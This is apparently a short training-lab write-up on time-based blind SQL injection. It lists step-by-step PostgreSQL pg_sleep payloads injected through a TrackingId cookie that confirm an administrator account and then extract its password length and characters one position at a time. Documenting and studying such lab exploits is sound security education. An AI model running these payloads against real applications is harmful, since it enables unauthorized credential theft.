## Lab 13. Blind SQL injection with time delays and information retrieval
`SQL` query execution does not return any message to the UI. Attacker does not if `SQL` attack is successful or not based on the response.

### Vulnerability
Time delays executing

### Steps
1) `TrackingId=x'%3BSELECT+CASE+WHEN+(1=1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END--` The response takes 10 seconds.
2) `TrackingId=x'%3BSELECT+CASE+WHEN+(1=2)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END--` The response takes no delay.
3) `TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--` to confirm there is a user `administrator`
4) Find password length:
```sql
TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+LENGTH(password)>1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```
5) Use **Burp Repeater** to find password characters:
```sql
TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+SUBSTRING(password,1,1)='§a§')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```
6) Repeat for each character position:
```sql
TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+SUBSTRING(password,2,1)='§a§')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--
```